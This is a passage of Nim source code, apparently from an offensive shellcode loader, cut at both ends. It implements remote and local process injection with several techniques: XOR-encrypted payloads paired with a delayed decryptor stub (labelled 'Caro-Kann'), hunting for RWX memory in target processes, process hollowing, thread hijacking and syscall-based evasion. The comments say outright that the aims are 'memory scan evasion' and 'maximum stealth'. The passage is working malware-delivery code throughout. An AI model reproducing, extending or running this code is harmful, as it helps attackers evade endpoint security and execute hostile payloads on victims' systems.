        ) == 0:
          when defined(VERBOSE):
            echo &"[!] CreateProcess failed: {GetLastError()}"
          quit(1)

      when defined(VERBOSE):
        echo &"[+] Created suspended process: PID {pi.dwProcessId}"

      # Inject using Caro-Kann hollowing (encrypted shellcode + decryptor stub)
      if not caroKannHollow(pi, encryptedShellcode, xorKey):
        when defined(VERBOSE):
          echo "[!] Caro-Kann hollowing failed"
        discard TerminateProcess(pi.hProcess, 1)
        quit(1)

      # Resume the process - it will execute decryptor stub at entry point
      when defined(VERBOSE):
        echo "[*] Resuming process - decryptor stub will execute"

      # Use NtResumeThread syscall when in syscall mode, otherwise use WinAPI
      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        var suspendCount: ULONG
        let status = NtResumeThread(pi.hThread, addr suspendCount)
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtResumeThread failed: 0x{status:X}"
          discard TerminateProcess(pi.hProcess, 1)
          quit(1)
        when defined(VERBOSE):
          echo &"[+] NtResumeThread succeeded (suspend count: {suspendCount})"
      else:
        let resumeResult = ResumeThread(pi.hThread)
        if resumeResult == cast[DWORD](-1):
          when defined(VERBOSE):
            echo "[!] ResumeThread failed"
          discard TerminateProcess(pi.hProcess, 1)
          quit(1)

      when defined(VERBOSE):
        echo "[+] Caro-Kann + Process Hollowing successful"

      # Clean up handles
      CloseHandle(pi.hThread)
      CloseHandle(pi.hProcess)

    # === RWX HUNTING + CARO-KANN: Hybrid approach for large payloads in small RWX ===
    elif USE_RWX_HUNT and USE_CARO_INLINE and not USE_WORKER_FACTORY and not USE_POOL_PARTY_WAIT:
      when defined(VERBOSE):
        echo "[*] Using RWX Hunting + Caro-Kann Inline (polymorphic)"
        echo &"[*] Target: {RWX_TARGET_PROCESS}"
        echo &"[*] Inline stub in existing RWX, encrypted payload in RW"

      # Generate random XOR key
      var xorKey: uint32 = cast[uint32](rand(high(int)))

      # Encrypt shellcode with XOR32
      let encryptedShellcode = xorEncrypt32(shellcode, xorKey)

      # Hunt for RWX region (needs only stub size ~164 bytes)
      const STUB_SIZE = 200  # Buffer for inline stub
      let (hProcess, rwxAddr, rwxSize) = huntRwxTarget(RWX_TARGET_PROCESS, cast[SIZE_T](STUB_SIZE))
      if hProcess == 0 or rwxAddr == nil:
        when defined(VERBOSE):
          echo &"[!] RWX hunting failed for {RWX_TARGET_PROCESS}"
        quit(1)

      when defined(VERBOSE):
        echo &"[+] Found RWX: 0x{cast[uint64](rwxAddr):016X} ({rwxSize} bytes)"

      # Allocate RW memory for encrypted shellcode
      var shellcodeAddr: PVOID = nil
      var shellcodeSize = cast[SIZE_T](encryptedShellcode.len)
      let allocStatus = NtAllocateVirtualMemory(hProcess, addr shellcodeAddr, 0,
                                                addr shellcodeSize, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
      if allocStatus != 0:
        when defined(VERBOSE):
          echo &"[!] NtAllocateVirtualMemory failed: 0x{allocStatus:08X}"
        CloseHandle(hProcess)
        quit(1)

      when defined(VERBOSE):
        echo &"[+] Allocated {encryptedShellcode.len} bytes at 0x{cast[uint64](shellcodeAddr):016X}"

      # Write encrypted shellcode to RW memory
      var bytesWritten: SIZE_T
      let writeStatus = NtWriteVirtualMemory(hProcess, shellcodeAddr,
                                            unsafeAddr encryptedShellcode[0],
                                            cast[SIZE_T](encryptedShellcode.len),
                                            addr bytesWritten)
      if writeStatus != 0:
        when defined(VERBOSE):
          echo &"[!] NtWriteVirtualMemory failed: 0x{writeStatus:08X}"
        CloseHandle(hProcess)
        quit(1)

      # Get function addresses for stub (valid in remote process too)
      when defined(iatHashing):
        let sleepAddr = cast[pointer](getSleep())
        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          let ntProtectAddr = cast[pointer](GetProcAddress(GetModuleHandleA("ntdll.dll"),
                                                           "NtProtectVirtualMemory"))
        else:
          let ntProtectAddr = cast[pointer](getVirtualProtect())
      else:
        let sleepAddr = cast[pointer](GetProcAddress(GetModuleHandleA("kernel32.dll"), "Sleep"))
        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          let ntProtectAddr = cast[pointer](GetProcAddress(GetModuleHandleA("ntdll.dll"),
                                                           "NtProtectVirtualMemory"))
        else:
          let ntProtectAddr = cast[pointer](GetProcAddress(GetModuleHandleA("kernel32.dll"),
                                                           "VirtualProtect"))

      # Generate inline Caro-Kann stub
      let stubData = generateCaroKannStub(shellcodeAddr, encryptedShellcode.len, xorKey,
                                         cast[DWORD](CARO_SLEEP_MS), sleepAddr, ntProtectAddr)

      when defined(VERBOSE):
        echo &"[+] Generated {stubData.len} byte inline stub"

      # Write stub to existing RWX region
      let stubWriteStatus = NtWriteVirtualMemory(hProcess, rwxAddr, unsafeAddr stubData[0],
                                                  cast[SIZE_T](stubData.len), addr bytesWritten)
      if stubWriteStatus != 0:
        when defined(VERBOSE):
          echo &"[!] Failed to write stub: 0x{stubWriteStatus:08X}"
        CloseHandle(hProcess)
        quit(1)

      # Create remote thread at RWX stub
      var hThread: HANDLE
      let threadStatus = NtCreateThreadEx(addr hThread, 0x1FFFFF, nil, hProcess,
                                         rwxAddr, nil, 0, 0, 0, 0, nil)
      if threadStatus != 0:
        when defined(VERBOSE):
          echo &"[!] NtCreateThreadEx failed: 0x{threadStatus:08X}"
        CloseHandle(hProcess)
        quit(1)

      when defined(VERBOSE):
        echo "[+] RWX hunting + Caro-XOR2 injection successful!"
        echo &"[*] Stub: 0x{cast[uint64](rwxAddr):016X} (existing RWX)"
        echo &"[*] Payload: 0x{cast[uint64](shellcodeAddr):016X} (new RW)"

      CloseHandle(hThread)
      CloseHandle(hProcess)

    elif USE_RWX_HUNT and USE_CARO_KANN and not USE_WORKER_FACTORY and not USE_POOL_PARTY_WAIT:
      when defined(VERBOSE):
        echo "[*] Using RWX Hunting + Caro-Kann hybrid injection"
        echo &"[*] Target: {RWX_TARGET_PROCESS}"
        echo &"[*] Stub in existing RWX, encrypted payload in RW"

      # Generate random XOR key
      var xorKey: uint32 = cast[uint32](rand(high(int)))
      var encryptedShellcode = xorEncrypt(shellcode, xorKey)

      # Load Caro-Kann stub
      var stub = loadCaroKannStub()

      # Hunt for RWX region (needs only stub size ~1.5KB)
      let (hProcess, rwxAddr, rwxSize) = huntRwxTarget(RWX_TARGET_PROCESS, cast[SIZE_T](stub.len))
      if hProcess == 0 or rwxAddr == nil:
        when defined(VERBOSE):
          echo &"[!] RWX hunting failed for {RWX_TARGET_PROCESS}"
        quit(1)

      when defined(VERBOSE):
        echo &"[+] Found RWX: 0x{cast[uint64](rwxAddr):016X} ({rwxSize} bytes)"

      # Allocate RW memory for encrypted shellcode
      var shellcodeAddr: PVOID = nil
      var shellcodeSize = cast[SIZE_T](encryptedShellcode.len)
      let allocStatus = NtAllocateVirtualMemory(hProcess, addr shellcodeAddr, 0,
                                                 addr shellcodeSize, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
      if allocStatus != 0:
        when defined(VERBOSE):
          echo &"[!] NtAllocateVirtualMemory failed: 0x{allocStatus:08X}"
        CloseHandle(hProcess)
        quit(1)

      # Write encrypted shellcode to RW memory
      var bytesWritten: SIZE_T
      let writeStatus = NtWriteVirtualMemory(hProcess, shellcodeAddr,
                                              addr encryptedShellcode[0],
                                              cast[SIZE_T](encryptedShellcode.len),
                                              addr bytesWritten)
      if writeStatus != 0:
        when defined(VERBOSE):
          echo &"[!] NtWriteVirtualMemory failed: 0x{writeStatus:08X}"
        CloseHandle(hProcess)
        quit(1)

      # Patch Caro-Kann stub eggs
      patchCaroKannStub(stub, shellcodeAddr, shellcode.len, xorKey)

      # Write stub to existing RWX region
      let stubWriteStatus = NtWriteVirtualMemory(hProcess, rwxAddr, addr stub[0],
                                                   cast[SIZE_T](stub.len), addr bytesWritten)
      if stubWriteStatus != 0:
        when defined(VERBOSE):
          echo &"[!] Failed to write stub: 0x{stubWriteStatus:08X}"
        CloseHandle(hProcess)
        quit(1)

      # Create remote thread at stub
      var hThread: HANDLE
      let threadStatus = NtCreateThreadEx(addr hThread, 0x1FFFFF, nil, hProcess,
                                           rwxAddr, nil, 0, 0, 0, 0, nil)
      if threadStatus != 0:
        when defined(VERBOSE):
          echo &"[!] NtCreateThreadEx failed: 0x{threadStatus:08X}"
        CloseHandle(hProcess)
        quit(1)

      when defined(VERBOSE):
        echo "[+] RWX hunting + Caro-Kann injection successful!"
        echo &"[*] Stub: 0x{cast[uint64](rwxAddr):016X} (existing RWX)"
        echo &"[*] Payload: 0x{cast[uint64](shellcodeAddr):016X} (new RW)"

      CloseHandle(hThread)
      CloseHandle(hProcess)

    # === RWX HUNTING: Direct injection into existing RWX memory ===
    elif USE_RWX_HUNT and not USE_CARO_KANN and not USE_WORKER_FACTORY and not USE_POOL_PARTY_WAIT:
      when defined(VERBOSE):
        echo "[*] Using RWX Hunting injection"
        echo &"[*] Target: {RWX_TARGET_PROCESS}"

      # Hunt for RWX region (needs full shellcode size)
      let (hProcess, rwxAddr, rwxSize) = huntRwxTarget(RWX_TARGET_PROCESS, cast[SIZE_T](shellcode.len))
      if hProcess == 0 or rwxAddr == nil:
        when defined(VERBOSE):
          echo &"[!] RWX hunting failed for {RWX_TARGET_PROCESS}"
          echo &"[*] Need RWX >= {shellcode.len} bytes"
        quit(1)

      when defined(VERBOSE):
        echo &"[+] Found RWX: 0x{cast[uint64](rwxAddr):016X} ({rwxSize} bytes)"

      # Write shellcode directly to existing RWX
      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        var bytesWritten: SIZE_T
        let writeStatus = NtWriteVirtualMemory(hProcess, rwxAddr, addr shellcode[0],
                                                cast[SIZE_T](shellcode.len), addr bytesWritten)
        if writeStatus != 0:
          when defined(VERBOSE):
            echo &"[!] NtWriteVirtualMemory failed: 0x{writeStatus:08X}"
          CloseHandle(hProcess)
          quit(1)
      else:
        # WinAPI fallback
        var bytesWritten: SIZE_T
        if WriteProcessMemory(hProcess, rwxAddr, addr shellcode[0], cast[SIZE_T](shellcode.len), addr bytesWritten) == 0:
          when defined(VERBOSE):
            echo &"[!] WriteProcessMemory failed: {GetLastError()}"
          CloseHandle(hProcess)
          quit(1)

      # Create remote thread at shellcode
      var hThread: HANDLE
      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        let threadStatus = NtCreateThreadEx(addr hThread, 0x1FFFFF, nil, hProcess,
                                             rwxAddr, nil, 0, 0, 0, 0, nil)
        if threadStatus != 0:
          when defined(VERBOSE):
            echo &"[!] NtCreateThreadEx failed: 0x{threadStatus:08X}"
          CloseHandle(hProcess)
          quit(1)
      else:
        # WinAPI fallback
        hThread = CreateRemoteThread(hProcess, nil, 0, cast[LPTHREAD_START_ROUTINE](rwxAddr), nil, 0, nil)
        if hThread == 0:
          when defined(VERBOSE):
            echo &"[!] CreateRemoteThread failed: {GetLastError()}"
          CloseHandle(hProcess)
          quit(1)

      when defined(VERBOSE):
        echo "[+] RWX hunting injection successful!"
        echo &"[*] No new RWX allocation (used existing memory)"

      CloseHandle(hThread)
      CloseHandle(hProcess)

    # === CARO-KANN INLINE + TAIL-CALL CHAIN: Polymorphic stub + callstack spoofing ===
    elif USE_CARO_INLINE and USE_TAIL_CALL_CHAIN and not USE_FIBERS and not USE_FIBERS_MANUAL:
      when defined(VERBOSE):
        echo "[*] Using Caro-Kann Inline + Tail-Call Chain (MAXIMUM STEALTH)"
        echo &"[*] Decryptor will sleep {CARO_SLEEP_MS}ms before decryption"
        echo "[*] Polymorphic XOR stub → Tail-call chain → Thread pool"

      # Generate random XOR key
      var xorKey: uint32 = cast[uint32](rand(high(int)))

      # Setup Caro-Kann Inline (polymorphic) (allocate memory, encrypt, generate stub)
      let (stubAddr, stubSize) = setupCaroKannXor2(shellcode, xorKey, CARO_SLEEP_MS)

      if stubAddr == nil:
        when defined(VERBOSE):
          echo "[!] Caro-Kann Inline (polymorphic) setup failed"
        quit(1)

      when defined(VERBOSE):
        echo &"[+] Caro-Kann Inline stub ready at 0x{cast[ByteAddress](stubAddr):X}"
        echo &"[*] Stub size: {stubSize} bytes"
        echo "[*] Executing via tail-call chain..."

      # Execute stub via tail-call chain (will handle beacon infinite loop)
      if not executeViaTailCallChain(stubAddr, stubSize):
        when defined(VERBOSE):
          echo "[!] Tail-call chain execution failed"
        quit(1)

      # Never reached for beacons (infinite loop in executeViaTailCallChain)
      when defined(VERBOSE):
        echo "[+] Caro-Kann + Tail-call chain complete"

    # === CARO-KANN INLINE MODE: Inline-generated stub with XOR encryption ===
    elif USE_CARO_INLINE and not USE_FIBERS and not USE_FIBERS_MANUAL and not USE_POOL_PARTY_WAIT and not USE_WORKER_FACTORY and not USE_MODULE_STOMPING and not USE_THREADLESS and not USE_CALLBACK_CHAIN and not USE_TAIL_CALL_CHAIN and not USE_EARLY_BIRD:
      # Generate random XOR key
      var xorKey: uint32 = cast[uint32](rand(high(int)))

      # Check if remote injection is requested (compile-time decision)
      when SPAWN_PROCESS_PATH != "" or INJECT_PROCESS_NAME != "":
        # === REMOTE CARO-XOR2: Inline-generated stub for remote process ===
        when defined(VERBOSE):
          echo "[*] Remote Caro-Kann Inline (polymorphic) injection mode"
          echo &"[*] Decryptor will sleep {CARO_SLEEP_MS}ms before decryption"
          echo "[*] Two-stage memory: RW encrypted + RX inline stub"

        var pi: PROCESS_INFORMATION

        # MODE 1: Spawn new process
        when SPAWN_PROCESS_PATH != "":
          when defined(VERBOSE):
            echo &"[*] Spawning process: {SPAWN_PROCESS_PATH}"

          when USE_PPID_SPOOF or USE_BLOCK_NON_MS:
            pi = spawnSuspended(SPAWN_PROCESS_PATH)
            if pi.hProcess == 0:
              when defined(VERBOSE): echo "[!] CreateProcess failed"
              quit(1)
          else:
            var si: STARTUPINFOA
            si.cb = cast[DWORD](sizeof(STARTUPINFOA))

            var cmdLine = newString(SPAWN_PROCESS_PATH.len + 1)
            cmdLine[0 ..< SPAWN_PROCESS_PATH.len] = SPAWN_PROCESS_PATH
            cmdLine[SPAWN_PROCESS_PATH.len] = '\0'

            if CreateProcessA(nil, cast[LPSTR](addr cmdLine[0]), nil, nil, FALSE,
                             CREATE_SUSPENDED, nil, nil, addr si, addr pi) == 0:
              when defined(VERBOSE):
                echo &"[!] CreateProcess failed: {GetLastError()}"
              quit(1)

          when defined(VERBOSE):
            echo &"[+] Spawned process PID: {pi.dwProcessId}"

        # MODE 2: Inject into existing process
        elif INJECT_PROCESS_NAME != "":
          when defined(VERBOSE):
            echo &"[*] Finding process: {INJECT_PROCESS_NAME}"

          # Get current username
          var currentUser: array[256, char]
          var userSize: DWORD = 256
          if GetUserNameA(cast[LPSTR](addr currentUser), addr userSize) == 0:
            when defined(VERBOSE):
              echo &"[!] GetUserName failed: {GetLastError()}"
            quit(1)

          let currentUsername = ($cast[cstring](addr currentUser)).toLowerAscii()

          # Find process
          let hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
          if hSnapshot == INVALID_HANDLE_VALUE:
            when defined(VERBOSE):
              echo &"[!] CreateToolhelp32Snapshot failed: {GetLastError()}"
            quit(1)

          var pe32: PROCESSENTRY32
          pe32.dwSize = cast[DWORD](sizeof(PROCESSENTRY32))
          var foundPID: DWORD = 0

          if Process32First(hSnapshot, addr pe32) != 0:
            while true:
              let procName = ($cast[cstring](addr pe32.szExeFile)).toLowerAscii()
              if procName == INJECT_PROCESS_NAME.toLowerAscii():
                let hProc = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pe32.th32ProcessID)
                if hProc != 0:
                  var hToken: HANDLE
                  if OpenProcessToken(hProc, TOKEN_QUERY, addr hToken) != 0:
                    var userInfo: array[1024, byte]
                    var returnLength: DWORD
                    if GetTokenInformation(hToken, cast[TOKEN_INFORMATION_CLASS](1), cast[PVOID](addr userInfo), 1024, addr returnLength) != 0:
                      var userName: array[256, char]
                      var userNameSize: DWORD = 256
                      var domainName: array[256, char]
                      var domainSize: DWORD = 256
                      var sidType: SID_NAME_USE
                      let pTokenUser = cast[ptr TOKEN_USER](addr userInfo)
                      if LookupAccountSidA(nil, pTokenUser.User.Sid, cast[LPSTR](addr userName), addr userNameSize,
                                          cast[LPSTR](addr domainName), addr domainSize, addr sidType) != 0:
                        let procUsername = ($cast[cstring](addr userName)).toLowerAscii()
                        if procUsername == currentUsername:
                          foundPID = pe32.th32ProcessID
                          when defined(VERBOSE):
                            echo &"[+] Found process: {procName} (PID {foundPID})"
                          CloseHandle(hToken)
                          CloseHandle(hProc)
                          break
                    CloseHandle(hToken)
                  CloseHandle(hProc)
              if Process32Next(hSnapshot, addr pe32) == 0:
                break

          CloseHandle(hSnapshot)

          if foundPID == 0:
            when defined(VERBOSE):
              echo &"[!] No matching process found: {INJECT_PROCESS_NAME}"
            quit(1)

          # Open process
          when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
            var clientId: CLIENT_ID
            clientId.UniqueProcess = cast[HANDLE](foundPID)
            clientId.UniqueThread = 0
            var oa: OBJECT_ATTRIBUTES
            oa.Length = cast[ULONG](sizeof(OBJECT_ATTRIBUTES))
            let status = NtOpenProcess(addr pi.hProcess, PROCESS_ALL_ACCESS, addr oa, addr clientId)
            if status != 0:
              when defined(VERBOSE):
                echo &"[!] NtOpenProcess failed: {status:#x}"
              quit(1)
          else:
            pi.hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, foundPID)
            if pi.hProcess == 0:
              when defined(VERBOSE):
                echo &"[!] OpenProcess failed: {GetLastError()}"
              quit(1)

          pi.dwProcessId = foundPID

        # Check if using WTH - if so, use dedicated WTH+XOR2 procedure
        when USE_THREAD_HIJACK:
          # WTH + Caro-XOR2: Use dedicated procedure that handles everything
          when defined(VERBOSE):
            echo "[*] Using Waiting Thread Hijacking + Caro-Kann Inline (polymorphic)"
            echo "[*] WTH+XOR2 will handle all injection steps internally"

          # Resume spawned process if needed (for thread pool initialization)
          when SPAWN_PROCESS_PATH != "":
            when defined(VERBOSE):
              echo "[*] WTH: Resuming process for thread pool initialization..."
            discard ResumeThread(pi.hThread)
            Sleep(5000)  # Wait for thread pool workers
            CloseHandle(pi.hThread)

          # Call WTH+XOR2 integration (handles encrypt, allocate, stub, hijack)
          if not executeWTHInjectionCaroKannXor2(pi.dwProcessId, shellcode, xorKey, cast[DWORD](CARO_SLEEP_MS)):
            when defined(VERBOSE):
              echo "[!] WTH + Caro-XOR2 injection failed"
            when SPAWN_PROCESS_PATH != "":
              discard TerminateProcess(pi.hProcess, 1)
            quit(1)

          when defined(VERBOSE):
            echo "[+] WTH + Caro-XOR2 injection complete!"

          when SPAWN_PROCESS_PATH != "":
            CloseHandle(pi.hProcess)
        else:
          # Traditional remote injection: manual steps
          # REMOTE: Encrypt shellcode with XOR32
          let encryptedShellcode = xorEncrypt32(shellcode, xorKey)

          # Step 1: Allocate RW memory for encrypted shellcode
          var payloadAddr: PVOID = nil
          var payloadSize: SIZE_T = cast[SIZE_T](encryptedShellcode.len)
          when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
            let status1 = NtAllocateVirtualMemory(pi.hProcess, addr payloadAddr, 0,
                                                 addr payloadSize, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
            if status1 != 0:
              when defined(VERBOSE):
                echo &"[!] NtAllocateVirtualMemory (payload) failed: {status1:#x}"
              quit(1)
          else:
            payloadAddr = VirtualAllocEx(pi.hProcess, nil, payloadSize, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
            if payloadAddr == nil:
              when defined(VERBOSE):
                echo &"[!] VirtualAllocEx failed: {GetLastError()}"
              quit(1)

          # Step 2: Write encrypted shellcode
          var bytesWritten: SIZE_T
          when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
            let status2 = NtWriteVirtualMemory(pi.hProcess, payloadAddr, unsafeAddr encryptedShellcode[0],
                                              cast[SIZE_T](encryptedShellcode.len), addr bytesWritten)
            if status2 != 0:
              when defined(VERBOSE):
                echo &"[!] NtWriteVirtualMemory failed: {status2:#x}"
              quit(1)
          else:
            if WriteProcessMemory(pi.hProcess, payloadAddr, unsafeAddr encryptedShellcode[0],
                                 cast[SIZE_T](encryptedShellcode.len), addr bytesWritten) == 0:
              when defined(VERBOSE):
                echo &"[!] WriteProcessMemory failed: {GetLastError()}"
              quit(1)

          when defined(VERBOSE):
            echo &"[+] Wrote {bytesWritten} bytes of encrypted shellcode at {cast[uint64](payloadAddr):016X}"

          # Step 3: Get function addresses for stub (valid in remote process too)
          when defined(iatHashing):
            let sleepAddr = cast[pointer](getSleep())
            when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
              let ntProtectAddr = cast[pointer](GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtProtectVirtualMemory"))
            else:
              let ntProtectAddr = cast[pointer](getVirtualProtect())
          else:
            let sleepAddr = cast[pointer](GetProcAddress(GetModuleHandleA("kernel32.dll"), "Sleep"))
            when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
              let ntProtectAddr = cast[pointer](GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtProtectVirtualMemory"))
            else:
              let ntProtectAddr = cast[pointer](GetProcAddress(GetModuleHandleA("kernel32.dll"), "VirtualProtect"))

          # Step 4: Generate inline stub
          let stubData = generateCaroKannStub(payloadAddr, encryptedShellcode.len, xorKey,
                                             cast[DWORD](CARO_SLEEP_MS), sleepAddr, ntProtectAddr)

          # Step 5: Allocate RX memory for stub
          var stubAddr: PVOID = nil
          var stubSize: SIZE_T = 4096
          when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
            let status3 = NtAllocateVirtualMemory(pi.hProcess, addr stubAddr, 0,
                                                 addr stubSize, MEM_COMMIT or MEM_RESERVE, PAGE_EXECUTE_READ)
            if status3 != 0:
              when defined(VERBOSE):
                echo &"[!] NtAllocateVirtualMemory (stub) failed: {status3:#x}"
              quit(1)
          else:
            stubAddr = VirtualAllocEx(pi.hProcess, nil, stubSize, MEM_COMMIT or MEM_RESERVE, PAGE_EXECUTE_READ)
            if stubAddr == nil:
              when defined(VERBOSE):
                echo &"[!] VirtualAllocEx failed: {GetLastError()}"
              quit(1)

          # Step 6: Temporarily change stub to RW to write
          var oldProtect: ULONG
          var protectAddr: PVOID = stubAddr
          var protectSize: SIZE_T = stubSize
          when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
            let status4 = NtProtectVirtualMemory(pi.hProcess, addr protectAddr, addr protectSize,
                                                PAGE_READWRITE, addr oldProtect)
            if status4 != 0:
              when defined(VERBOSE):
                echo &"[!] NtProtectVirtualMemory (RW) failed: {status4:#x}"
              quit(1)
          else:
            var oldProtectDword: DWORD
            if VirtualProtectEx(pi.hProcess, stubAddr, stubSize, PAGE_READWRITE, addr oldProtectDword) == 0:
              when defined(VERBOSE):
                echo &"[!] VirtualProtectEx failed: {GetLastError()}"
              quit(1)

          # Step 7: Write stub
          when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
            let status5 = NtWriteVirtualMemory(pi.hProcess, stubAddr, unsafeAddr stubData[0],
                                              cast[SIZE_T](stubData.len), addr bytesWritten)
            if status5 != 0:
              when defined(VERBOSE):
                echo &"[!] NtWriteVirtualMemory (stub) failed: {status5:#x}"
              quit(1)
          else:
            if WriteProcessMemory(pi.hProcess, stubAddr, unsafeAddr stubData[0],
                                 cast[SIZE_T](stubData.len), addr bytesWritten) == 0:
              when defined(VERBOSE):
                echo &"[!] WriteProcessMemory failed: {GetLastError()}"
              quit(1)

          # Step 8: Restore stub to RX
          protectAddr = stubAddr
          protectSize = stubSize
          when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
            let status6 = NtProtectVirtualMemory(pi.hProcess, addr protectAddr, addr protectSize,
                                                PAGE_EXECUTE_READ, addr oldProtect)
            if status6 != 0:
              when defined(VERBOSE):
                echo &"[!] NtProtectVirtualMemory (RX) failed: {status6:#x}"
              quit(1)
          else:
            var oldProtectDword: DWORD
            if VirtualProtectEx(pi.hProcess, stubAddr, stubSize, PAGE_EXECUTE_READ, addr oldProtectDword) == 0:
              when defined(VERBOSE):
                echo &"[!] VirtualProtectEx failed: {GetLastError()}"
              quit(1)

          when defined(VERBOSE):
            echo &"[+] Stub written at {cast[uint64](stubAddr):016X} (164 bytes)"

          # Step 9: Create remote thread pointing to stub
          var hThread: HANDLE
          when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
            let status7 = NtCreateThreadEx(addr hThread, 0x1FFFFF, nil, pi.hProcess,
                                          stubAddr, nil, 0, 0, 0, 0, nil)
            if status7 != 0:
              when defined(VERBOSE):
                echo &"[!] NtCreateThreadEx failed: {status7:#x}"
              quit(1)
          else:
            hThread = CreateRemoteThread(pi.hProcess, nil, 0, cast[LPTHREAD_START_ROUTINE](stubAddr),
                                         nil, 0, nil)
            if hThread == 0:
              when defined(VERBOSE):
                echo &"[!] CreateRemoteThread failed: {GetLastError()}"
              quit(1)

          when defined(VERBOSE):
            echo "[+] Remote Caro-XOR2 injection complete"
            echo &"[*] Stub will Sleep({CARO_SLEEP_MS}ms), decrypt, change to RX, execute"

          # Resume spawned process if needed
          when SPAWN_PROCESS_PATH != "":
            discard ResumeThread(pi.hThread)
            CloseHandle(pi.hThread)

          CloseHandle(hThread)
          CloseHandle(pi.hProcess)

      else:
        # === LOCAL CARO-XOR2: Inline-generated stub for local process ===
        when defined(VERBOSE):
          echo "[*] Local Caro-Kann Inline (polymorphic) mode"
          echo &"[*] Decryptor will sleep {CARO_SLEEP_MS}ms before decryption"

        # Setup Caro-Kann Inline (polymorphic) (allocate memory, encrypt, generate stub)
        let (stubAddr, stubSize) = setupCaroKannXor2(shellcode, xorKey, CARO_SLEEP_MS)

        if stubAddr == nil:
          when defined(VERBOSE):
            echo "[!] Caro-Kann Inline (polymorphic) setup failed"
          quit(1)

        when defined(VERBOSE):
          echo &"[+] Caro-Kann Inline (polymorphic) setup complete"
          echo &"[+] Stub at: {cast[uint64](stubAddr):016X}"

        # Execute stub directly via CreateThread
        when defined(VERBOSE):
          echo "[*] Creating thread to execute decryptor stub..."

        let hThread = CreateThread(nil, 0, cast[LPTHREAD_START_ROUTINE](stubAddr), nil, 0, nil)
        if hThread == 0:
          when defined(VERBOSE):
            echo &"[!] CreateThread failed: {GetLastError()}"
          quit(1)

        when defined(VERBOSE):
          echo "[+] Decryptor thread created successfully!"

        # Wait for thread to complete
        discard WaitForSingleObject(hThread, INFINITE)
        CloseHandle(hThread)

    # === CARO-KANN MODE: Two-stage injection to evade kernel memory scans ===
    elif USE_CARO_KANN and not USE_FIBERS and not USE_FIBERS_MANUAL and not USE_POOL_PARTY_WAIT and not USE_WORKER_FACTORY and not USE_CALLBACK_CHAIN and not USE_EARLY_BIRD:
      when defined(VERBOSE):
        echo "[*] Using Caro-Kann memory scan evasion"
        echo &"[*] Decryptor will sleep {CARO_SLEEP_MS}ms before decryption"

      # Generate random XOR key per-payload (patched into stub via Egg 4)
      var xorKey: uint32 = cast[uint32](rand(high(int)))

      # XOR encrypt the shellcode
      when defined(VERBOSE):
        echo "[*] XOR encrypting shellcode..."
      var encryptedShellcode = xorEncrypt(shellcode, xorKey)

      # Check if remote injection is requested (compile-time decision)
      when SPAWN_PROCESS_PATH != "" or INJECT_PROCESS_NAME != "":
        # === REMOTE CARO-KANN WITH PRE-COMPILED STUB ===
        # Full implementation using decryptprotect.bin stub:
        #   1. Allocate RW memory in remote process for ENCRYPTED shellcode
        #   2. Write XOR-encrypted shellcode
        #   3. Load pre-compiled decryptor stub (decryptprotect.bin)
        #   4. Patch stub eggs with shellcode address, size, and XOR key
        #   5. Allocate RW memory for stub, write it, protect to RX
        #   6. Create thread pointing to STUB (not shellcode!)
        #   7. Stub sleeps, decrypts RW shellcode, protects to RX, jumps

        var pi: PROCESS_INFORMATION  # Will hold process handle/PID

        # MODE 1: Spawn new process (compile-time conditional)
        when SPAWN_PROCESS_PATH != "":
          when defined(VERBOSE):
            echo &"[*] Remote Caro-Kann injection mode: spawning {SPAWN_PROCESS_PATH}"
            echo "[*] Using pre-compiled decryptor stub with full evasion"
            echo &"[*]   - Sleep: {CARO_SLEEP_MS}ms delay before decryption"
            echo &"[*]   - Memory: RW (encrypted) → RX (after decrypt)"

          # Spawn target process in suspended state
          when USE_PPID_SPOOF or USE_BLOCK_NON_MS:
            pi = spawnSuspended(SPAWN_PROCESS_PATH)
            if pi.hProcess == 0:
              when defined(VERBOSE): echo "[!] CreateProcess failed"
              quit(1)
          else:
            var si: STARTUPINFOA
            si.cb = cast[DWORD](sizeof(STARTUPINFOA))

            var cmdLine = newString(SPAWN_PROCESS_PATH.len + 1)
            cmdLine[0 ..< SPAWN_PROCESS_PATH.len] = SPAWN_PROCESS_PATH
            cmdLine[SPAWN_PROCESS_PATH.len] = '\0'

            if CreateProcessA(
              nil,
              cast[LPSTR](addr cmdLine[0]),
              nil,
              nil,
              FALSE,
              CREATE_SUSPENDED,
              nil,
              nil,
              addr si,
              addr pi
            ) == 0:
              when defined(VERBOSE):
                echo &"[!] CreateProcess failed: {GetLastError()}"
              quit(1)

          when defined(VERBOSE):
            echo &"[+] Spawned process PID: {pi.dwProcessId}"

          # If using WTH, resume process early to let it initialize thread pool
          when USE_THREAD_HIJACK:
            when defined(VERBOSE):
              echo "[*] WTH enabled: Resuming process to initialize thread pool workers..."
            discard ResumeThread(pi.hThread)

            # Give the process time to initialize and create thread pool workers
            when defined(VERBOSE):
